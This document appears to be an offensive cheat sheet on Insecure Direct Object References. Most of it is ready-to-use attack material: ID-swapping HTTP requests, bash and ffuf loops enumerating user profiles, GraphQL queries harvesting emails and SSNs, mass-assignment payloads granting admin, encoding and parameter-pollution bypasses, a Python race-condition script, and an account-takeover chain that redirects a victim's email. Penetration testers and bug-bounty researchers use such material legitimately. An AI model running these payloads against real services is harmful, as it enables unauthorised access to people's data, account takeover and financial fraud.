# Insecure Direct Object References (IDOR)

> Insecure Direct Object References (IDOR) occur when an application exposes internal implementation objects — such as database keys, file paths, or resource identifiers — to users without proper access control. By manipulating these references, an attacker can access unauthorized data belonging to other users, escalate privileges, or perform actions on behalf of other accounts. IDOR is classified under OWASP Top 10 A01:2021 — Broken Access Control.

## Summary

* [Tools](#tools)
* [IDOR Types](#idor-types)
    * [Horizontal Privilege Escalation](#horizontal-privilege-escalation)
    * [Vertical Privilege Escalation](#vertical-privilege-escalation)
* [Finding IDORs](#finding-idors)
    * [Sequential Integer IDs](#sequential-integer-ids)
    * [UUIDs and GUIDs](#uuids-and-guids)
    * [Encoded and Hashed References](#encoded-and-hashed-references)
* [Parameter Tampering](#parameter-tampering)
    * [URL Path Parameters](#url-path-parameters)
    * [Query Parameters](#query-parameters)
    * [POST Body Parameters](#post-body-parameters)
    * [Header and Cookie Parameters](#header-and-cookie-parameters)
* [IDOR in API Endpoints](#idor-in-api-endpoints)
    * [REST APIs](#rest-apis)
    * [GraphQL APIs](#graphql-apis)
* [Mass Assignment and Parameter Pollution](#mass-assignment-and-parameter-pollution)
* [IDOR in File Access](#idor-in-file-access)
* [IDOR in Function-Level Access](#idor-in-function-level-access)
* [Automation with Burp Autorize](#automation-with-burp-autorize)
* [Bypassing IDOR Protections](#bypassing-idor-protections)
    * [Encoding and Wrapping](#encoding-and-wrapping)
    * [HTTP Parameter Pollution](#http-parameter-pollution)
    * [Race Conditions](#race-conditions)
    * [Wildcard and Array Tricks](#wildcard-and-array-tricks)
* [Impact Escalation](#impact-escalation)
* [Labs](#labs)
* [References](#references)


## Tools

* [PortSwigger/Autorize](https://github.com/PortSwigger/Autorize) — Burp extension for automatic authorization testing
* [iangcarroll/cookiemonster](https://github.com/iangcarroll/cookiemonster) — Detect and exploit IDOR in cookies
* [s0md3v/Parth](https://github.com/s0md3v/Parth) — Heuristic vulnerable parameter scanner
* [Quitten/Autorize](https://github.com/Quitten/Autorize) — Original Autorize extension
* [PortSwigger/AuthMatrix](https://github.com/SecurityInnovation/AuthMatrix) — Multi-user authorization testing Burp extension
* [ffuf](https://github.com/ffuf/ffuf) — Fast web fuzzer for IDOR enumeration
* [Burp Intruder](https://portswigger.net/burp/documentation/desktop/tools/intruder) — Built-in Burp tool for parameter fuzzing


## IDOR Types

### Horizontal Privilege Escalation

Access data or perform actions belonging to another user at the **same** privilege level.

```http
# Viewing another user's profile
GET /api/users/1001/profile HTTP/1.1   ← Your profile
GET /api/users/1002/profile HTTP/1.1   ← Another user's profile

# Viewing another user's orders
GET /api/orders/5001 HTTP/1.1          ← Your order
GET /api/orders/5002 HTTP/1.1          ← Someone else's order

# Downloading another user's documents
GET /api/documents/download?id=7001    ← Your document
GET /api/documents/download?id=7002    ← Another user's document

# Modifying another user's data
PUT /api/users/1002/settings HTTP/1.1
{"email": "attacker@evil.com"}         ← Change victim's email
```

### Vertical Privilege Escalation

Access data or perform actions at a **higher** privilege level.

```http
# Regular user accessing admin endpoints
GET /api/admin/users HTTP/1.1
GET /api/admin/settings HTTP/1.1
POST /api/admin/users/1001/role HTTP/1.1
{"role": "admin"}

# Accessing internal/management functions
GET /api/internal/metrics HTTP/1.1
GET /api/management/logs HTTP/1.1
DELETE /api/admin/users/1002 HTTP/1.1
```


## Finding IDORs

### Sequential Integer IDs

The easiest IDOR to exploit — predictable, enumerable IDs.

```bash
# Enumerate user profiles
for id in $(seq 1 1000); do
    response=$(curl -s -o /dev/null -w "%{http_code}:%{size_download}" \
                    -H "Authorization: Bearer TOKEN" \
                    "https://target.com/api/users/$id/profile")
    code=$(echo $response | cut -d: -f1)
    size=$(echo $response | cut -d: -f2)
    [ "$code" = "200" ] && echo "User $id: $code ($size bytes)"
done

# Enumerate with ffuf
ffuf -u "https://target.com/api/users/FUZZ/profile" \
     -w <(seq 1 10000) \
     -H "Authorization: Bearer TOKEN" \
     -mc 200 -t 50
```

### UUIDs and GUIDs

UUIDs are harder to guess but can often be leaked.

```
# Sources of UUID leakage:
- API responses that include other users' IDs in lists
- Search results, comments, or public profiles
- JavaScript source code and API documentation
- Error messages containing user references
- Referer headers when navigating between pages
- WebSocket messages broadcasting user IDs
- Predictable UUID v1 (timestamp + MAC-based)

# UUID v1 is based on timestamp and MAC address — partially predictable
# If you have one UUID v1, you can generate nearby UUIDs
python3 -c "
import uuid
known = uuid.UUID('550e8400-e29b-11d4-a716-446655440000')
# UUID v1 time component can be predicted for tokens generated close together
print(f'Version: {known.version}')
print(f'Timestamp: {known.time}')
print(f'Node (MAC): {known.node:012x}')
"
```

### Encoded and Hashed References

```bash
# Base64-encoded IDs
echo "MTAwMQ==" | base64 -d    # 1001
echo -n "1002" | base64         # MTAwMg==

# Hex-encoded IDs
echo -n "1001" | xxd -p         # 31303031
echo "31303032" | xxd -r -p     # 1002

# MD5/SHA hashed IDs (requires knowing the scheme)
echo -n "1001" | md5sum          # Hash for user 1001
echo -n "1002" | md5sum          # Hash for user 1002

# Common patterns:
# /api/users/BASE64(user_id)/profile
# /api/documents/MD5(document_id)/download
# /api/files/HEX(filename)/view

# URL-safe Base64
echo -n '{"user_id":1001}' | base64 | tr '+/' '-_' | tr -d '='
# Modify and re-encode
echo -n '{"user_id":1002}' | base64 | tr '+/' '-_' | tr -d '='
```


## Parameter Tampering

### URL Path Parameters

```http
GET /api/v1/users/1001/invoices HTTP/1.1      ← Your invoices
GET /api/v1/users/1002/invoices HTTP/1.1      ← Victim's invoices

GET /user/profile/john.doe HTTP/1.1            ← Your profile
GET /user/profile/jane.admin HTTP/1.1          ← Admin's profile

GET /files/users/1001/document.pdf HTTP/1.1    ← Your document
GET /files/users/1002/document.pdf HTTP/1.1    ← Victim's document
```

### Query Parameters

```http
GET /api/invoice?user_id=1001 HTTP/1.1         ← Your invoice
GET /api/invoice?user_id=1002 HTTP/1.1         ← Victim's invoice

GET /dashboard?account=ACC001 HTTP/1.1         ← Your account
GET /dashboard?account=ACC002 HTTP/1.1         ← Victim's account

# Multiple parameter locations
GET /api/data?id=1001&user=me HTTP/1.1
GET /api/data?id=1002&user=me HTTP/1.1         ← Server may only check "user"
```

### POST Body Parameters

```http
POST /api/transfer HTTP/1.1
Content-Type: application/json

{"from_account": "1001", "to_account": "attacker", "amount": 1000}
↓ Change from_account
{"from_account": "1002", "to_account": "attacker", "amount": 1000}

# Form data
POST /api/update-email HTTP/1.1
Content-Type: application/x-www-form-urlencoded

user_id=1001&new_email=attacker@evil.com
↓
user_id=1002&new_email=attacker@evil.com

# XML body
<request>
  <userId>1002</userId>
  <action>getProfile</action>
</request>
```

### Header and Cookie Parameters

```http
# User ID in cookie
Cookie: user_id=1001; session=abc123
↓
Cookie: user_id=1002; session=abc123

# User reference in custom header
X-User-Id: 1001
↓
X-User-Id: 1002

# API key tied to a user
X-API-Key: user_1001_key_abc
↓
X-API-Key: user_1002_key_def    (if key format is predictable)
```


## IDOR in API Endpoints

### REST APIs

```bash
# Common IDOR-prone REST patterns
GET    /api/v1/users/{id}
GET    /api/v1/users/{id}/orders
GET    /api/v1/orders/{id}
GET    /api/v1/invoices/{id}/download
PUT    /api/v1/users/{id}/settings
DELETE /api/v1/users/{id}/data
POST   /api/v1/users/{id}/password-reset
GET    /api/v1/organizations/{org_id}/members
GET    /api/v1/projects/{project_id}/secrets

# Test by swapping IDs between two authenticated accounts
# Account A: GET /api/v1/users/AAA/orders → 200 (own data)
# Account A: GET /api/v1/users/BBB/orders → 200 (IDOR!) or 403 (secure)
```

### GraphQL APIs

```graphql
# GraphQL IDOR — query another user's data
query {
  user(id: "1002") {
    email
    phone
    ssn
    orders {
      id
      total
      items { name, price }
    }
  }
}

# Mutations affecting other users
mutation {
  updateUser(id: "1002", input: { email: "attacker@evil.com" }) {
    id
    email
  }
}

# Batch queries for enumeration
query {
  user1: user(id: "1") { email }
  user2: user(id: "2") { email }
  user3: user(id: "3") { email }
  user4: user(id: "4") { email }
}

# Introspection to discover types and fields
query {
  __schema {
    types {
      name
      fields { name, args { name, type { name } } }
    }
  }
}
```


## Mass Assignment and Parameter Pollution

```http
# Mass assignment — add undocumented fields to modify access
PUT /api/users/1001 HTTP/1.1
Content-Type: application/json

{
  "name": "Attacker",
  "email": "attacker@evil.com",
  "role": "admin",
  "isAdmin": true,
  "is_verified": true,
  "account_type": "premium",
  "credit_balance": 99999,
  "permissions": ["admin", "superuser", "billing"]
}

# Discover hidden parameters
# 1. Check API documentation / Swagger / OpenAPI specs
# 2. Inspect JavaScript source for field names
# 3. Check error messages when sending invalid fields
# 4. Use Arjun or Param Miner to discover hidden params

# Parameter pollution in GET
GET /api/user?id=1001&id=1002
# Server may process only the last value → returns 1002's data

# JSON pollution
{"user_id": 1001, "user_id": 1002}
# Some parsers take the last occurrence
```


## IDOR in File Access

```http
# Direct file reference
GET /uploads/users/1001/avatar.jpg HTTP/1.1
GET /uploads/users/1002/avatar.jpg HTTP/1.1

# Document download with filename
GET /api/download?file=report_1001.pdf HTTP/1.1
GET /api/download?file=report_1002.pdf HTTP/1.1

# Cloud storage signed URLs
GET /api/documents/1001/signed-url HTTP/1.1
# Returns: https://s3.amazonaws.com/bucket/users/1001/doc.pdf?Signature=xxx
GET /api/documents/1002/signed-url HTTP/1.1
# Returns: https://s3.amazonaws.com/bucket/users/1002/doc.pdf?Signature=yyy

# Predictable file paths
/uploads/invoices/INV-2024-0001.pdf
/uploads/invoices/INV-2024-0002.pdf
/backups/db_backup_20241201.sql
/exports/users_export_1001.csv
```


## IDOR in Function-Level Access

```http
# Administrative actions accessible to regular users
POST /api/admin/delete-user HTTP/1.1
{"user_id": "1002"}

POST /api/admin/change-role HTTP/1.1
{"user_id": "1001", "role": "admin"}

# Accessing other users' workflows
POST /api/users/1002/approve HTTP/1.1
POST /api/users/1002/suspend HTTP/1.1
POST /api/orders/5002/refund HTTP/1.1
POST /api/tickets/3001/close HTTP/1.1

# Password change without old password verification
POST /api/users/1002/change-password HTTP/1.1
{"new_password": "attacker_password"}
```


## Automation with Burp Autorize

```
Setup:
1. Install Autorize from BApp Store
2. Configure two browser sessions:
   - Session A: High-privilege user (admin) → main Burp proxy
   - Session B: Low-privilege user → copy the session cookie

3. In Autorize:
   - Paste the low-privilege cookie in the cookie field
   - Set filters to focus on API endpoints
   - Enable interception

4. Browse the application as the high-privilege user
5. Autorize replays every request with the low-privilege cookie
6. Results show:
   - Green: Properly enforced (403/401 with low-priv cookie)
   - Red: IDOR! (200 with low-priv cookie — unauthorized access)
   - Orange: Different response (needs manual review)

Alternative tools:
- AuthMatrix: Multi-user role testing matrix
- Auto Repeater: Automatic request replay with modified parameters
- Match and Replace rules for session swapping
```


## Bypassing IDOR Protections

### Encoding and Wrapping

```bash
# URL encoding
/api/users/1002           → /api/users/%31%30%30%32
/api/users/1002           → /api/users/1%30%30%32

# Double URL encoding
/api/users/%31%30%30%32   → /api/users/%2531%2530%2530%2532

# Base64 wrapping
/api/users/MTAwMg==       (base64 of "1002")

# JSON wrapping
{"id": 1002}              → {"id": "1002"}         (string instead of int)
{"id": 1002}              → {"id": [1002]}         (array)
{"id": 1002}              → {"id": {"$eq": 1002}}  (NoSQL operator)
{"id": 1002}              → {"id": 1002.0}         (float)

# XML wrapping
<id>1002</id>
<id><![CDATA[1002]]></id>

# Negative IDs or boundary values
/api/users/-1             (may resolve to admin or last user)
/api/users/0              (may resolve to system/root user)
/api/users/999999999      (integer overflow)
```

### HTTP Parameter Pollution

```http
# Send the parameter twice with different values
GET /api/user?id=1001&id=1002 HTTP/1.1

# Server-specific behavior:
# ASP.NET:   id = "1001,1002"
# PHP:       id = "1002" (last wins)
# Flask:     id = "1001" (first wins)
# Express:   id = ["1001", "1002"] (array)

# Pollution across locations
GET /api/user?id=1001 HTTP/1.1
Content-Type: application/json
{"id": 1002}
# Body may override query parameter
```

### Race Conditions

```python
import asyncio, aiohttp

async def race_idor():
    url = "https://target.com/api/claim-reward"
    headers = {"Authorization": "Bearer TOKEN"}

    async with aiohttp.ClientSession() as session:
        tasks = []
        for _ in range(50):
            tasks.append(session.post(url, json={"reward_id": "1002"}, headers=headers))
        responses = await asyncio.gather(*tasks)
        for r in responses:
            if r.status == 200:
                print(f"Success: {await r.text()}")

asyncio.run(race_idor())
```

### Wildcard and Array Tricks

```http
# Array of IDs
GET /api/users?ids[]=1001&ids[]=1002&ids[]=1003

# Wildcard
GET /api/users/*/profile
GET /api/users/all/data

# Range
GET /api/users?id_min=1&id_max=9999

# GraphQL aliases for batch access
query {
  a: user(id: "1") { email, ssn }
  b: user(id: "2") { email, ssn }
  c: user(id: "3") { email, ssn }
}
```


## Impact Escalation

| Starting IDOR | Escalation Path | Final Impact |
|---|---|---|
| View other user's profile | Extract email/phone | Phishing, social engineering |
| View other user's orders | Extract payment info | Financial fraud |
| Change other user's email | Trigger password reset | Full account takeover |
| Access admin user's data | Extract admin API keys | Full system compromise |
| Download other user's files | Access sensitive documents | Data breach |
| Modify other user's settings | Disable MFA, change password | Account takeover |
| Access billing endpoints | Modify payment methods | Financial theft |
| Read internal API data | Extract secrets/credentials | Lateral movement |

```
# Account takeover chain via IDOR:
1. IDOR: Change victim's email → PUT /api/users/1002 {"email": "attacker@evil.com"}
2. Request password reset for the new email
3. Reset password via token sent to attacker's email
4. Login as victim
5. Access all victim's data, payment methods, connected accounts
```


## Labs

* [PortSwigger — Insecure Direct Object References](https://portswigger.net/web-security/access-control/idor)
* [PortSwigger — IDOR Lab](https://portswigger.net/web-security/access-control/lab-insecure-direct-object-references)
* [OWASP WebGoat — Access Control Flaws](https://owasp.org/www-project-webgoat/)
* [HackTheBox — IDOR Challenges](https://www.hackthebox.com/)
* [TryHackMe — IDOR Room](https://tryhackme.com/)
* [DVWA — Insecure CAPTCHA and Access Control](https://github.com/digininja/DVWA)


## References

* [OWASP — Insecure Direct Object References](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/05-Authorization_Testing/04-Testing_for_Insecure_Direct_Object_References)
* [OWASP Top 10 A01:2021 — Broken Access Control](https://owasp.org/Top10/A01_2021-Broken_Access_Control/)
* [PortSwigger — Access Control Vulnerabilities](https://portswigger.net/web-security/access-control)
* [HackTricks — IDOR](https://book.hacktricks.xyz/pentesting-web/idor)
* [Bug Bounty Bootcamp — IDOR](https://nostarch.com/bug-bounty-bootcamp)
* [PayloadsAllTheThings — Insecure Direct Object References](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Insecure%20Direct%20Object%20References)
* [Intigriti — IDOR Techniques](https://blog.intigriti.com/)
